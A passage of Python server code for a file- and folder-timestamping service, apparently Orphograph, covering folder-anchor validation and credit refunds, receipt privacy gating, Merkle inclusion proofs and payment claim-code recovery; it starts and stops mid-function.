            # _json_response, NOT _reject: `_reject` is defined as a LOCAL
            # function further down this same body, so Python binds the name
            # local for the whole function and calling it here raised
            # UnboundLocalError -- the operator got a 500 with no detail
            # instead of the 503 with retry guidance, precisely when the
            # service was deliberately paused. This also matches the sibling
            # branch in /api/anchor (see the same toggle above). No credit has
            # been consumed at this point, so _reject's refund path is not
            # needed here anyway.
            _json_response(self, 503, {
                "error": "anchoring temporarily unavailable",
                "detail": "Calendar service unavailable. Anchoring is temporarily disabled.",
            })
            return
        # Authentication / paid-path: same precedence as /api/anchor.
        pack_token = self.headers.get("X-Pack-Token", "").strip()
        pack_consumed = False
        pack_available = bool(pack_token and credits.balance(pack_token) > 0)

        def _reject(code: int, payload: dict) -> None:
            """Respond to a REJECTED folder anchor, refunding the credit.

            Validation precedes accounting. Failures after the eventual
            consume still refund exactly once through this responder.
            """
            if pack_consumed:
                credits.refund_credit(pack_token, reason="folder-anchor-rejected")
                payload = {**payload, "credit_refunded": True}
            if code == 400:
                _folder_reject_limiter.check(client_key)
            _json_response(self, code, payload)

        def _limited(retry_after: float) -> None:
            Handler._record_demand(self,
                "free_limit_reached", auth_path="free", surface="folder",
                outcome="limited")
            _send_rate_limited(self, int(retry_after) + 1, {
                "error": "rate limit exceeded",
                "retry_after_seconds": int(retry_after) + 1,
                "limit_per_day": ANCHOR_RATE_CAPACITY,
                "hint": "Buy a Pack or sign in to anchor without rate limits.",
            })

        client_key = self._client_key()
        api_key = self.headers.get("X-Orpho-Api-Key", "").strip()
        api_key_email = api_keys.email_for_key(api_key) if api_key else None
        api_key_active = bool(api_key_email and _subscription_active_for(api_key_email))
        subscriber_email = api_key_email or (self._session_email() if not pack_available else None)
        subscription_active = api_key_active or _subscription_active_for(subscriber_email)
        # Both gates look without spending, before the body is read: a caller
        # whose manifests keep failing, or a free caller with no allowance
        # left, is answered before 8 MB is parsed. Spending stays after
        # validation, so input that fails still costs no allowance.
        reject_tokens = _folder_reject_limiter.peek(client_key)
        if reject_tokens < 1.0:
            retry = int((1.0 - reject_tokens) / FOLDER_REJECT_REFILL) + 1
            _send_rate_limited(self, retry, {
                "error": "too many rejected manifests",
                "detail": ("Recent manifests from this address failed validation. "
                           "Nothing was charged; check the manifest and retry later."),
                "retry_after_seconds": retry,
            })
            return
        if not pack_available and not subscription_active:
            free_tokens = _anchor_limiter.peek(client_key)
            if free_tokens < 1.0:
                _limited((1.0 - free_tokens) / _anchor_limiter.refill_per_sec)
                return
        payload = self._anchor_payload(MAX_FOLDER_MANIFEST_BYTES)
        if payload is None:
            _folder_reject_limiter.check(client_key)
            return
        error = self._anchor_input_error(payload)
        if error:
            _reject(400, {"error": error})
            return
        # Accept either { manifest: {...}, client_label?: "..." } or the raw
        # manifest as the top-level object. The frontend currently posts the
        # raw manifest; future API consumers may wrap it. The
        # algorithm-tag check is unambiguous because the wrapper shape has no
        # "algorithm" field.
        if isinstance(payload.get("manifest"), dict):
            manifest = payload["manifest"]
        elif payload.get("algorithm") == merkle.ALGORITHM:
            manifest = payload
        else:
            _reject(400, {"error": "manifest is required"})
            return
        if manifest.get("signature") is not None and not isinstance(manifest["signature"], dict):
            _reject(400, {"error": "manifest signature must be an object"})
            return
        leaves = manifest.get("leaves")
        if not isinstance(leaves, list) or not leaves or len(leaves) > MAX_FOLDER_LEAVES:
            _reject(400, {
                "error": "manifest leaves must be a non-empty list",
                "max_leaves": MAX_FOLDER_LEAVES,
            })
            return
        # Reconstruct the tree from the manifest. from_manifest re-derives
        # every leaf from (path, file_sha256) and the full set of internal
        # nodes, then refuses to instantiate if the recomputed root does not
        # equal manifest.root_hex. This protects against a tampered manifest
        # in which the leaves do not actually commit to the stated root.
        try:
            tree = merkle.MerkleTree.from_manifest(manifest)
        except (KeyError, TypeError, ValueError, AttributeError, RecursionError,
                OverflowError) as e:
            # OverflowError: a leaf size of 1e400 or Infinity parses as a JSON
            # float and int() of it overflows.
            _reject(400, {"error": f"manifest invalid: {e}"})
            return
        # Optional edit-lineage elements (design: docs/DESIGN_EDIT_LINEAGE.md).
        # Validate BEFORE anchoring so a malformed lineage costs a 400, not a
        # burned anchor. verify_tree=False: from_manifest already re-folded
        # the tree two lines up. A plain folder manifest returns None here
        # and anchors exactly as before.
        try:
            lineage_pre = engine.derive_lineage_from_manifest(manifest, verify_tree=False)
        except (ValueError, TypeError, KeyError, AttributeError, RecursionError,
                OverflowError) as e:
            _reject(400, {"error": f"lineage invalid: {e}"})
            return
        if lineage_pre is not None:
            # Fail-fast twin of attach_lineage's local-parent rule: if the
            # named parent receipt exists on this server, its anchored hash
            # must equal the committed parent root — catch the contradiction
            # before spending calendar submissions.
            parent_file = engine.RECEIPTS_DIR / lineage_pre["parent_receipt_id"] / "receipt.json"
            if parent_file.exists():
                try:
                    parent_rec = json.loads(parent_file.read_text())
                except (OSError, json.JSONDecodeError):
                    parent_rec = {}
                if parent_rec.get("hash_hex") != lineage_pre["parent_root"]:
                    _reject(400, {
                        "error": "lineage invalid: parent receipt exists but its "
                                 "anchored hash does not match the committed parent root",
                    })
                    return
        # Optional Ed25519 authorship signature. The signature block is
        # additive: a manifest with no signature anchors exactly as before.
        # If a signature IS present, it MUST verify — a manifest that claims
        # a signature but fails verification is worse than no signature.
        sig_verified: bool | None = None
        signer_kid: str | None = None
        if isinstance(manifest.get("signature"), dict):
            if manifest_signature is None:
                _reject(503, {
                    "error": "manifest signature verification unavailable in this build",
                    "detail": "Anchor the manifest without a signature block, or use a build with Ed25519 support.",
                })
                return
            ok, reason = manifest_signature.verify_manifest_signature(manifest)
            if not ok:
                _reject(400, {
                    "error": "manifest signature invalid",
                    "detail": reason,
                })
                return
            import receipt_export
            projected = receipt_export.manifest_view(manifest, redact_paths=False)
            if (manifest_signature.canonical_manifest_bytes(projected) !=
                    manifest_signature.canonical_manifest_bytes(manifest)):
                _reject(400, {"error": "signed manifest contains unsupported fields",
                              "detail": "Sign only manifest schema fields; place request options outside the manifest."})
                return
            sig_verified = True
            signer_kid = manifest["signature"].get("kid")
        root_hex = tree.root_hex()
        client_label = payload.get("client_label")
        if isinstance(client_label, str):
            client_label = client_label[:200]
        else:
            client_label = None
        # Optional office signature over (client_label, root) for the public
        # Standing Record; only scripts/weekly_anchor.py sends one. Checking
        # it here means a bad one costs its sender a 400 instead of sitting on
        # disk. What decides the page is the check made again every time the
        # list is built (server/standing_record.py), never this one.
        office_sig_hex = payload.get("office_signature")
        if office_sig_hex is not None:
            if standing_record is None or not standing_record.backend_available():
                _reject(503, {
                    "error": "office signature verification unavailable in this build",
                    "detail": "Anchor without office_signature, or use a build with Ed25519 support.",
                })
                return
            office_sig = standing_record.parse_signature(office_sig_hex)
            if office_sig is None:
                _reject(400, {"error": "office_signature must be 128 lowercase hex characters"})
                return
            if client_label is None or not standing_record.verifies(
                    client_label, root_hex, office_sig):
                _reject(400, {
                    "error": "office_signature does not verify",
                    "detail": ("It must be an office key's signature over this "
                               "request's client_label and the manifest root."),
                })
                return
        # Fail closed — see _reject_private. This path is where it bit us:
        # the daily repo anchor asks for private and has been publishing.
        # _reject refunds the pack credit and is the folder path's refunding
        # responder, so the 402 does not cost the caller an anchor.
        if bool(payload.get("private", False)) and not subscription_active:
            _reject(402, {
                "error": "private anchors require an active subscription",
                "detail": (
                    "This request asked for private: true, and this caller is "
                    "not subscription-authenticated. Rather than publish a "
                    "manifest you asked to keep private, no anchor was created."
                ),
                "how_to_proceed": (
                    "Authenticate with an active subscription (session cookie "
                    "or X-Orpho-Api-Key), or resend without `private`."
                ),
                "private_requested": True,
                "private_granted": False,
            })
            return
        want_private = bool(payload.get("private", False))
        # Opt-in: publish the manifest's file paths so a shared certificate
        # renders them to anyone (default keeps paths owner-only). Independent
        # of `private`, which gates the whole receipt to its owner.
        want_public_paths = bool(payload.get("paths_public", False))
        if pack_token:
            pack_consumed, _ = credits.consume_credit(pack_token)
        if not pack_consumed and not subscription_active:
            allowed, retry_after = _anchor_limiter.check(client_key)
            if not allowed:
                _limited(retry_after)
                return
        if pack_consumed:
            source = f"pack:{pack_token[:8]}"
        elif api_key_active:
            source = f"api:{api_key[:10]}"
        elif subscription_active:
            source = "sub:" + auth.email_id(subscriber_email)
        else:
            source = "free"
        try:
            record = engine.anchor_hash(
                root_hex,
                client_label=client_label,
                source=source,
                private=want_private,
                owner_id=auth.email_id(subscriber_email) if (want_private and subscriber_email) else None,
                account_id=(auth.email_id(subscriber_email)
                            if subscriber_email and source.startswith(("api:", "sub:")) else None),
            )
        except ValueError as e:
            _reject(400, {"error": str(e)})
            return
        # Persist the manifest alongside the receipt. The receipt's hash_hex
        # already equals manifest.root_hex, so the OTS anchor binds every
        # leaf transitively: tamper with a single path or file digest, the
        # root changes, the anchor no longer verifies.
        rid = record["receipt_id"]
        # The request body doubles as the manifest; store only the manifest's
        # own schema so request fields (notify_email, private, ...) never
        # land in manifest.json.
        import receipt_export
        manifest_to_store = receipt_export.manifest_view(manifest, redact_paths=False)
        manifest_to_store["receipt_id"] = rid
        manifest_to_store["kind"] = "folder"
        try:
            mpath = engine.RECEIPTS_DIR / rid / "manifest.json"
            mpath.write_text(json.dumps(manifest_to_store, indent=2))
            try:
                os.chmod(mpath, 0o600)
            except OSError:
                pass
        except OSError as e:
            _reject(500, {"error": f"could not persist manifest: {e}"})
            return
        # Mark the receipt itself as a folder anchor so verifiers know to
        # fetch the manifest in addition to the .ots files.
        #
        # The IN-MEMORY record must carry these too, not just the file. Every
        # consumer downstream in this handler is handed `record`, not a
        # re-read of the JSON: the receipt email branches on
        # record["kind"] == "folder" to decide whether to tell the customer to
        # keep a manifest or "the original file". Writing them only to disk
        # meant the email silently took the single-file branch — the fix
        # shipped in 82c0f94 never reached the wire, and the test missed it by
        # calling the mailer directly instead of driving the endpoint.
        record["kind"] = "folder"
        record["leaf_count"] = len(leaves)
        record["merkle_algorithm"] = merkle.ALGORITHM
        office_signed = False
        try:
            rfile = engine.RECEIPTS_DIR / rid / "receipt.json"
            on_disk = json.loads(rfile.read_text())
            on_disk["kind"] = "folder"
            on_disk["leaf_count"] = len(leaves)
            on_disk["merkle_algorithm"] = merkle.ALGORITHM
            if want_public_paths:
                on_disk["paths_public"] = True
            if sig_verified is not None:
                on_disk["signature_verified"] = sig_verified
                on_disk["signer_kid"] = signer_kid
            # The office signature is recorded only on an anchor a calendar
            # accepted. A 0-calendar receipt has no Bitcoin commitment and
            # never will; signed, it became the day's listed row and hid the
            # good same-day rerun, because "earliest signed row wins" (which
            # keeps a copied signature from taking over) chose it (bundle
            # review round 1). Unsigned, the job's missing-flag check fails
            # that run and the rerun is the only signed row.
            signing = office_sig_hex is not None and record["calendars_ok"] > 0
            if signing:
                on_disk[standing_record.FIELD] = office_sig_hex
            rfile.write_text(json.dumps(on_disk, indent=2))
            # Only once the write landed: a swallowed OSError (disk full, EIO)
            # used to leave the flag true with no signature on disk, and the
            # weekly job logged success for a row that is never listed
            # (bundle review round 2).
            office_signed = signing
        except OSError:
            pass
        # Mirror committed lineage onto the persisted receipt (design §2.4).
        # Pre-anchor validation above means this can only fail on a race;
        # the receipt itself is already real either way, so a late failure
        # is reported inside the response, never as an error status.
        lineage_out = None
        if lineage_pre is not None:
            try:
                lineage_out = engine.attach_lineage(rid, manifest_to_store)
            except ValueError as e:
                lineage_out = {**lineage_pre, "committed": False,
                               "error": f"lineage not mirrored: {e}"}
        folder_distinct = engine.receipt_distinct_counts(record)
        folder_low_redundancy = (
            folder_distinct["calendars_distinct_ok"] < MIN_CALENDARS_OK)
        response_body = {
            "receipt_id": rid,
            "root_hex": root_hex,
            "leaf_count": len(leaves),
            "kind": "folder",
            "merkle_algorithm": merkle.ALGORITHM,
            "calendars_ok": record["calendars_ok"],
            "calendars_total": record["calendars_total"],
            **folder_distinct,
            # The folder path returned the counts but not the verdict, so a
            # dataset anchored across two calendars looked as healthy as one
            # across four. Same flag, same threshold, same meaning.
            "low_redundancy": folder_low_redundancy,
            "created_at": record["created_at"],
            # Always report the privacy state. The folder response omitted it
            # entirely, so a caller who asked for private had no way to learn
            # the request had been dropped — the silence was half the defect.
            "private": want_private,
        }
        if lineage_out is not None:
            response_body["lineage"] = lineage_out
        if sig_verified is not None:
            response_body["signature_verified"] = sig_verified
            response_body["signer_kid"] = signer_kid
        if office_signed:
            # The weekly job treats a missing flag as a failed run: a server
            # that dropped the signature made a row the page will never list.
            response_body["office_signed"] = True
        if want_public_paths:
            response_body["paths_public"] = True

        # Receipt email + webhook. The folder path had NEITHER: a subscriber
        # anchoring a dataset got no anchor.created event, no receipt email,
        # and — because notify_email was never persisted — no notice when the
        # pin landed either. An integration watching the webhook stream saw
        # folder anchors simply not happen. Mirrors the single-file path
        # deliberately; the two diverging is what produced this gap.
        notify_email = payload.get("notify_email")
        candidate = ""
        if isinstance(notify_email, str):
            candidate = notify_email[:200].strip()
        if not candidate and subscription_active and subscriber_email:
            candidate = subscriber_email
        is_paid_anchor = pack_consumed or subscription_active or api_key_active
        if candidate and is_paid_anchor and EMAIL_RE.match(candidate) and needs_lowercase(candidate):
            # Ignored like a malformed address, as on the single-file path.
            response_body["notify_email_ignored"] = "email_needs_lowercase"
        elif candidate and is_paid_anchor and EMAIL_RE.match(candidate):
            mailer.send_receipt_email(candidate, record)
            try:
                rfile2 = engine.RECEIPTS_DIR / rid / "receipt.json"
                on_disk2 = json.loads(rfile2.read_text())
                on_disk2["notify_email"] = candidate
                rfile2.write_text(json.dumps(on_disk2, indent=2))
                record["notify_email"] = candidate
            except (OSError, json.JSONDecodeError):
                pass
        if subscription_active and subscriber_email:
            webhooks.dispatch("anchor.created", subscriber_email, {
                "receipt_id": rid,
                "hash_hex": record["hash_hex"],
                "sha512_hex": record.get("sha512_hex"),
                "created_at": record["created_at"],
                "client_label": record.get("client_label"),
                "calendars_ok": record["calendars_ok"],
                "calendars_total": record["calendars_total"],
                **folder_distinct,
                "low_redundancy": folder_low_redundancy,
                "private": want_private,
                # Folder-specific, so a receiver can tell the two apart
                # without a follow-up fetch.
                "kind": "folder",
                "leaf_count": len(leaves),
                "root_hex": root_hex,
                "receipt_url": f"{os.environ.get('SITE_URL', 'https://orphograph.com').rstrip('/')}/r/{rid}",
            })
        if pack_consumed:
            demand_auth_path = "pack"
        elif api_key_active:
            demand_auth_path = "api_key"
        elif subscription_active:
            demand_auth_path = "subscription"
        else:
            demand_auth_path = "free"
        Handler._record_demand(self,
            "anchor_succeeded",
            auth_path=demand_auth_path,
            surface="folder",
            outcome="success" if record["calendars_ok"] > 0 else "uncommitted",
            api_key=api_key if api_key_active else "",
            authenticated=api_key_active or subscription_active,
            paid=demand_auth_path != "free",
        )
        response_body["credit_refunded"] = False
        if pack_consumed and record["calendars_ok"] == 0:
            credits.refund_credit(pack_token, reason="folder-refund:no-calendars")
            response_body["credit_refunded"] = True
        _json_response(self, 200, response_body)

    def _handle_verify_folder(self, rid: str) -> None:
        """Return the receipt + manifest for a folder anchor.

        Private folder receipts gate on the session cookie identically to
        single-file private receipts.
        """
        record = engine.verify_receipt(rid)
        if not record.get("found"):
            _json_response(self, 404, {"receipt_id": rid, "found": False, "error": "receipt not found"})
            return
        is_owner = False
        # Privacy first: a private receipt answers exactly like a missing one
        # to anyone but its owner. Checking the kind first answered 400 "not a
        # folder anchor" for a private single-file receipt, which confirmed it
        # exists while /api/verify and /api/badge said 404.
        if record.get("private"):
            session_email = self._session_email()
            viewer_id = auth.email_id(session_email) if session_email else None
            if not viewer_id or viewer_id != record.get("owner_id"):
                _json_response(self, 404, {"receipt_id": rid, "found": False, "error": "receipt not found"})
                return
            is_owner = True
        else:
            session_email = self._session_email()
            viewer_id = auth.email_id(session_email) if session_email else None
            is_owner = bool(viewer_id and viewer_id == record.get("owner_id"))
            record.pop("owner_id", None)
        if record.get("kind") != "folder":
            _json_response(self, 400, {"error": "receipt is not a folder anchor"})
            return
        try:
            manifest = _read_receipt_manifest(rid)
        except (OSError, ValueError):
            _json_response(self, 500, {"error": "manifest missing"})
            return
        # Privacy guard: for a public folder receipt viewed by a non-owner,
        # do not echo the full leaf-path list — the path list is workflow
        # metadata that customers may not realise is public. The leaves still
        # appear by index (so verifiers can count and identify them by hash),
        # but the human-readable path is redacted unless the requester is the
        # owner. The full manifest is required to construct inclusion proofs,
        # but inclusion-proof requests already require the caller to KNOW the
        # path — so withholding the index is the right default.
        import receipt_export
        manifest = receipt_export.manifest_view(
            manifest, redact_paths=not is_owner and not record.get("paths_public"))
        _json_response(self, 200, {"receipt": record, "manifest": manifest})

    def _handle_inclusion_proof(self) -> None:
        """Return an inclusion proof for one path in a folder anchor.

        Query: ?receipt_id=<rid>&path=<posix-rel-path>
        Returns: { receipt_id, root_hex, path, file_sha256_hex, proof: [...] }
        The proof lets a third party verify locally that a specific file
        belonged to the anchored folder without seeing any other path.
        """
        from urllib.parse import urlparse, parse_qs
        qs = parse_qs(urlparse(self.path).query)
        rid = (qs.get("receipt_id", [""])[0]).strip()
        rel_path = (qs.get("path", [""])[0]).strip()
        if not RECEIPT_ID_RE.match(rid):
            _json_response(self, 400, {"error": "invalid receipt id"})
            return
        if not rel_path or len(rel_path) > 4096 or "\x00" in rel_path:
            _json_response(self, 400, {"error": "invalid path"})
            return
        record = engine.verify_receipt(rid)
        if not record.get("found") or record.get("kind") != "folder":
            _json_response(self, 404, {"error": "folder receipt not found"})
            return
        if record.get("private"):
            session_email = self._session_email()
            viewer_id = auth.email_id(session_email) if session_email else None
            if not viewer_id or viewer_id != record.get("owner_id"):
                _json_response(self, 404, {"error": "folder receipt not found"})
                return
        try:
            manifest = _read_receipt_manifest(rid)
        except (OSError, ValueError):
            _json_response(self, 500, {"error": "manifest missing"})
            return
        try:
            proof = _folder_inclusion_proof(manifest, rel_path)
        except ValueError as e:
            _json_response(self, 404, {"error": str(e)})
            return
        _json_response(self, 200, {"receipt_id": rid, **proof})

    def _handle_verify_output(self, rid: str) -> None:
        """GET /api/verify_output/<rid>?sha256=<64 hex>: is this output the
        one the receipt anchored (single), or one of its leaves (folder/run)?

        The server-side twin of the MCP tool `orphograph_verify_output`,
        answered from the office's own records. Privacy is the gate of
        /api/verify and /api/verify_folder: a private receipt answers 404,
        in the same shape as a missing one, to everyone but its owner, and
        that gate runs BEFORE anything about the receipt's kind or content
        is said. Read-only (HEAD runs this same code under safe_method).
        """
        from urllib.parse import urlparse, parse_qs
        qs = parse_qs(urlparse(self.path).query, keep_blank_values=True)
        given = qs.get("sha256", [])
        if len(given) != 1 or not _SHA256_HEX_RE.fullmatch(given[0]):
            _json_response(self, 400, {
                "error": "invalid sha256: pass exactly one sha256 query parameter, "
                         "64 hex characters (the SHA-256 of the output you received)"})
            return
        target = given[0].lower()
        record = engine.verify_receipt(rid)
        not_found = {"receipt_id": rid, "found": False, "error": "receipt not found"}
        if not record.get("found"):
            _json_response(self, 404, not_found)
            return
        session_email = self._session_email()
        viewer_id = auth.email_id(session_email) if session_email else None
        is_owner = bool(viewer_id and viewer_id == record.get("owner_id"))
        if record.get("private") and not is_owner:
            _json_response(self, 404, not_found)
            return
        anchored = record.get("hash_hex")
        anchored = anchored.lower() if isinstance(anchored, str) else ""
        site = os.environ.get("SITE_URL", "https://orphograph.com").rstrip("/")
        base = {
            "receipt_id": rid,
            "output_sha256_hex": target,
            "anchored_hash_sha256": anchored or None,
            "anchored_at_utc": record.get("created_at"),
            "btc_pinned_at_utc": record.get("btc_pinned_at"),
            "calendars_ok": record.get("calendars_ok"),
            "receipt_url": f"{site}/r/{rid}",
            "scope": _VERIFY_OUTPUT_SCOPE,
        }
        if record.get("kind") != "folder":
            _json_response(self, 200, {**base, "kind": "single",
                                       "match": bool(anchored) and anchored == target})
            return
        try:
            stored = _read_receipt_manifest(rid)
        except (OSError, ValueError, RecursionError):
            _json_response(self, 500, {"error": "manifest missing"})
            return
        leaves = stored.get("leaves") if isinstance(stored, dict) else None
        if not isinstance(leaves, list) or stored.get("root_hex") != anchored:
            # The office will not answer from a manifest that is not the one
            # its receipt anchored.
            _json_response(self, 500, {"error": "manifest does not match the anchored root"})
            return
        # Verify membership and non-membership against the same complete
        # anchored manifest. Decode digest bytes just as the tree does: an
        # admitted equivalent hex spelling is not evidence of absence.
        try:
            tree = merkle.MerkleTree.from_manifest(stored)
            hits = [i for i, leaf in enumerate(leaves)
                    if bytes.fromhex(leaf["file_sha256_hex"]).hex() == target]
        except (ValueError, KeyError, TypeError, AttributeError, RecursionError, OverflowError):
            _json_response(self, 500, {"error": "manifest does not match the anchored root"})
            return
        folder = {**base, "kind": "folder", "leaf_count": len(leaves)}
        if not hits:
            _json_response(self, 200, {**folder, "match": False})
            return
        # Path visibility follows the folder view this viewer is served
        # (receipt_export.manifest_view): owner, or a paths_public receipt.
        import receipt_export
        view = receipt_export.manifest_view(
            stored, redact_paths=not is_owner and not record.get("paths_public"))
        first = hits[0]
        path_visible = "path" in view["leaves"][first]
        try:
            proof = _folder_inclusion_proof(
                stored, leaves[first]["path"], leaf_index=first, tree=tree)
        except (ValueError, KeyError, TypeError, AttributeError, RecursionError, OverflowError):
            _json_response(self, 500, {"error": "manifest does not match the anchored root"})
            return
        proof["leaf_index"] = first
        proof["leaf_hex"] = leaves[first].get("leaf_hex")
        if not path_visible:
            # The sibling hashes are already public (every leaf_hex is in the
            # redacted view); the path is not, so it is withheld here too.
            proof.pop("path", None)
        out = {**folder, "match": True, "matched_leaf_count": len(hits),
               "path_visible": path_visible}
        if path_visible:
            out["path"] = leaves[first]["path"]
        out["inclusion_proof"] = proof
        _json_response(self, 200, out)

    def _handle_recover_payment(self) -> None:
        """Customer self-serve recovery: a customer who paid (Stripe) but
        never received their claim-code email or welcome email can recover
        without contacting support.

        Inputs: { stripe_session_id, email }
        Behavior:
          - Validates session_id shape
          - Rate-limits per IP (cheap to abuse otherwise)
          - Verifies Stripe says the session is paid AND the email
            matches the customer_email Stripe holds (cross-customer-leak guard)
          - For one-time-Pack mode: looks up the EXISTING claim_code from
            the credits ledger by source containing session_id; NEVER mints
            a new code. After the answer, re-sends it via
            _payment_recover_resend: the buyer's own pack to the buyer; a
            gift's code ONLY to the recipient on its ledger row, the buyer
            getting a no-code notice (founder decision 2026-10-17)
          - For subscription mode: issues a fresh magic-link via
            auth.issue_link_token (auto-supersedes prior tokens) and
            sends the welcome email with that link
          - All errors return a generic message — no PII leak in failure cases
        """
        # Light per-IP rate limit
        allowed, retry = _anchor_limiter.check(f"recover:{self._client_key()}")
        if not allowed:
            _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid request"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "invalid request"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "invalid request"})
            return
        wrong = _wrong_type_field(payload, "stripe_session_id", "email")
        if wrong:
            _json_response(self, 400, {"error": f"{wrong} must be a string"})
            return
        # The same field carries either a Stripe checkout session id
        # (cs_test_/cs_live_) or a crypto (NOWPayments) order id (np_...).
        sid = _json_str(payload, "stripe_session_id").strip()
        typed_email = _json_str(payload, "email")
        provided_email = typed_email.strip().lower()
        # Email shape is required for BOTH paths; check it once up front so the
        # generic 400 below is identical regardless of which path is taken.
        if not provided_email or "@" not in provided_email or len(provided_email) > 254:
            _json_response(self, 400, {"error": "invalid request"})
            return
        # Asked of the address as typed: lowered, it can already match another
        # buyer's. Before either path's lookup or the Stripe call.
        if needs_lowercase(typed_email):
            _refuse_email_needs_lowercase(self)
            return

        # ---- Crypto (NOWPayments) recovery branch -------------------------
        # A crypto buyer's order id begins with "np_". Dispatch BEFORE the
        # Stripe shape check (which would otherwise reject any non-cs_ id).
        # This branch NEVER mints: it looks up the already-issued claim code
        # and re-sends it only when the requester's email matches the ledger
        # row exactly. The per-IP rate limit above already applies; the
        # Stripe path below is left completely untouched.
        if sid.startswith("np_"):
            self._recover_crypto_claim(sid, provided_email)
            return

        # Strict shape check on the session id. Stripe ids are cs_test_ or
        # cs_live_ followed by alphanumerics + underscores.
        if not sid.startswith(("cs_test_", "cs_live_")) or len(sid) > 256 \
           or not _ascii_word(sid):
            _json_response(self, 400, {"error": "invalid request"})
            return
        if not stripe_api.is_configured():
            _json_response(self, 503, {"error": "recovery temporarily unavailable"})
            return
        # Fetch the session from Stripe and verify it is paid + email matches.
        result = stripe_api._request("GET", f"/checkout/sessions/{sid}")
        if not result.get("ok"):
            _json_response(self, 404, {"error": "session not found or not accessible"})
            return
        data = result.get("data") or {}
        payment_status = data.get("payment_status")
        if payment_status != "paid":
            _json_response(self, 400, {"error": "session is not in a paid state"})
            return
        stripe_email_as_stored = ((data.get("customer_details") or {}).get("email") or data.get("customer_email") or "").strip()
        stripe_email = stripe_email_as_stored.lower()
        if not stripe_email or stripe_email != provided_email:
            # Generic message — never confirm/deny which side mismatched.
            _json_response(self, 400, {"error": "session and email do not match"})
            return
        mode = data.get("mode") or ""

        if mode == "subscription":
            # No claim code to re-send. Issue a fresh magic-link sign-in
            # instrument; auth.issue_link_token auto-supersedes any prior
            # token, so re-running this is idempotent.
            token, _exp = auth.issue_link_token(provided_email)
            sent = mailer.send_subscription_welcome_email(
                to=provided_email,
                plan_label="Standing Order",
                signin_token=token,
            )
            sys.stderr.write(
                f"[recover] subscription path session={stripe_api.mask_session_ids(sid)} "
                f"email={auth.mask_email(provided_email)} email_sent={sent}\n"
            )
            _json_response(self, 200, {
                "ok": True,
                "mode": "subscription",
                "message": (
                    "A fresh sign-in instrument has been sent to the address "
                    "on file. The instrument is valid for twenty-four hours."
                ),
            })
            return

        # One-time Pack: look up the existing claim_code minted for this session.
        ledger_row = credits.find_claim_code_by_source(sid)
        if not ledger_row:
            # Paid session but no claim code yet — webhook may not have
            # processed yet, or there is a real fulfillment gap. Either
            # way: do NOT mint speculatively. Log for founder + ask
            # customer to retry in a few minutes.
            sys.stderr.write(
                f"[recover] NO CLAIM FOUND for paid session {stripe_api.mask_session_ids(sid)} "
                f"email={auth.mask_email(provided_email)} — likely webhook race or fulfillment gap\n"
            )
            try:
                # In the data directory, not under the source tree: a
                # server given its own data directory keeps the log there.
                gap_path = Path(os.environ.get(
                    "ORPHO_RECOVERY_GAP_LOG",
                    str(DATA_DIR / "recovery_gaps.jsonl"),
                ))
                gap_path.parent.mkdir(parents=True, exist_ok=True)
                with gap_path.open("a") as f:
                    f.write(json.dumps({
                        "ts": datetime.now(timezone.utc).isoformat(timespec="seconds"),
                        "session_id": sid,
                        "email": provided_email,
                        "payment_status": payment_status,
                        "mode": mode,
                    }, separators=(",", ":")) + "\n")
            except OSError:
                pass
            _json_response(self, 202, {
                "ok": False,
                "retryable": True,
                "message": (
                    "Payment is on file but fulfillment has not yet completed. "
                    "Try again in five minutes; the office has been notified."
                ),
            })
            return

        metadata = data.get("metadata")
        gift_message = (metadata.get("gift_message") if isinstance(metadata, dict) else "") or ""
        if not isinstance(gift_message, str):
            gift_message = ""
        # One answer, sent before any mail, for a gift and for the buyer's own
        # pack: the body says the same thing and the mail (one send, or two
        # for a gift) happens after it, so neither tells a gift apart.
        _json_response(self, 200, {
            "ok": True,
            "mode": "payment",
            "message": (
                "The claim instrument has been re-sent to the address it was "
                "issued to. For a gift that is the recipient's address, and "
                "the buyer is sent a notice without the code. It is the same "
                "instrument originally issued — no duplicate has been minted."
            ),
        })
        threading.Thread(
            target=_payment_recover_resend,
            args=(ledger_row, stripe_email_as_stored, sid, gift_message),
            name="payment-recover", daemon=True).start()

    def _recover_crypto_claim(self, order_id: str, provided_email: str) -> None:
        """Crypto (NOWPayments) self-serve claim-code recovery.

        A crypto buyer whose claim-code email never arrived can re-trigger it
        here. We look up the EXISTING claim code minted for `order_id` and
        re-send it — we NEVER mint. The most important line is the
        cross-customer-leak guard: the requester's email MUST equal the email
        on the ledger row (case-insensitive, stripped). On any failure —
        bad shape, order not found, OR email mismatch — we return the EXACT
        SAME generic error the Stripe path returns, so the endpoint cannot be
        used to enumerate orders or confirm whether an address is on file.

        Pre-state: caller has already (a) applied the per-IP rate limit and
        (b) validated `provided_email` shape. `provided_email` is already
        stripped + lower-cased by the caller.
        """
        # 1. Validate order_id shape: [A-Za-z0-9_-], length 1..64.
        if not (1 <= len(order_id) <= 64) or not _ascii_word(order_id, "_-"):
            _json_response(self, 400, {"error": "invalid request"})
            return

        # 2. Look up the EXISTING claim code by source. Never mint.
        # Only this order's own crypto mint ("nowpayments:<invoice>:<order_id>",
        # order id LAST), matched inside the scan so a later row sharing some
        # other part cannot stand in for it or hide it. This closes the
        # 200-vs-400 enumeration oracle and the unsolicited-resend vector, on
        # top of the email guard below.
        ledger_row = credits.find_nowpayments_mint(order_id)

        # 3. CROSS-CUSTOMER-LEAK GUARD (load-bearing): the request email must
        #    equal the ledger-row email exactly (case-insensitive, stripped).
        #    Not-found (including any id that is not this order's own) and
        #    email mismatch collapse to the SAME generic 400 — no enumeration, no confirmation of which differed.
        row_email = ((ledger_row or {}).get("email") or "").strip().lower()
        if not ledger_row or not row_email or row_email != provided_email:
            sys.stderr.write(
                f"[recover] crypto recovery DENIED order={order_id} "
                f"email={auth.mask_email(provided_email)} "
                f"(no match or email mismatch)\n"
            )
            _json_response(self, 400, {"error": "invalid request"})
            return

        # 4. Match. Re-send the EXISTING code via the same mailer the Stripe
        #    path and the webhook use. Mirror the one-time-Pack success body.
        claim_code = ledger_row["claim_code"]
        credit_count = int(ledger_row.get("credits_delta", 0))
        sent = mailer.send_pack_claim_email(ledger_row["email"].strip(), claim_code, credit_count)
        sys.stderr.write(
            f"[recover] resent crypto claim_code for order={order_id} "
